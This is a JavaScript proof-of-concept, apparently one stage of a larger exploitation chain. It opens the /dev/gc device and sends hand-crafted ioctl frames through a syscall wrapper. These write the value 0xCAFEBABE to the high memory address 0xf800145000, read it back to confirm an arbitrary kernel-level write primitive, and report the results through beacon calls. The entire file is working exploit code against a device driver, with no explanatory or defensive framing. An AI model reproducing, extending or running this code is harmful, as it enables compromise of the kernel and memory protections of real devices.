// probe481 — replicate probe355's writeframe/copytc byte-for-byte.
// R1 copyreg(0x28ed) (probe355 layout) | R2 RD | R3 writeframe 0xCAFEBABE
// -> 0xf800145000 | R4 copytc | R5 RD (expect 0xCAFEBABE)
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133;
const LO = 0x00145000, HI = 0x000000f8;
let P = 0, F = 0, C = 0, ro = 0, fd = -1, base = -1, val = -1;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function copyreg(reg) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000); write32(F + 0x0c, 0x00000000);
  write32(F + 0x10, reg); write32(F + 0x14, 0); write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0);
}
function writeframe(value, lo, hi) {
  zero(F);
  write32(F + 0x30, 0x80000000);
  write32(F + 0x34, 0x80000000);
  write32(F + 0x38, 0xc0001000);
  write32(F + 0x3c, 0x00000000);
  write32(F + 0x04, 0xc0033700);
  write32(F + 0x08, 0x00000200);
  write32(F + 0x0c, lo);
  write32(F + 0x10, hi);
  write32(F + 0x14, value);
  write32(F + 0x18, 0xc0001000);
  write32(F + 0x1c, 0x00000000);
}
function copytc(lo, hi) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000); write32(F + 0x0c, 0x00100002);
  write32(F + 0x10, lo); write32(F + 0x14, hi); write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.POC_ROUNDS = 7;
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function oracle() { return Number((u64(ro) >> 8n) & 0xffffffffn); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const FR = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: tag });
  const RD = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: tag });
  const CL = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: tag });
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, ER];
  if (R === 1) { copyreg(0x28ed); return [FR('p'), CL('xp'), ER]; }
  if (R === 2) return [RD('r0'), ER];
  if (R === 3) { writeframe(0xCAFEBABE, LO, HI); return [FR('w'), CL('xw'), ER]; }
  if (R === 4) { copytc(LO, HI); return [FR('c'), CL('xc'), ER]; }
  if (R === 5) return [RD('r1'), ER];
  return [ER];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) { fd = n(v[1]); beacon('P481O', `fd=${fd}`); return false; }
  if (R === 2) { base = oracle(); beacon('P481P', `28ed=0x${base.toString(16)}`); return false; }
  if (R === 5) { val = oracle(); beacon('P481A', `val=0x${val.toString(16)}`); return false; }
  if (R === 6) { beacon('P481', `28ed=0x${base.toString(16)}|val=0x${val.toString(16)}|ok=${val === 0xCAFEBABE ? 1 : 0}`); return false; }
  return false;
}
function poc_finish() {}
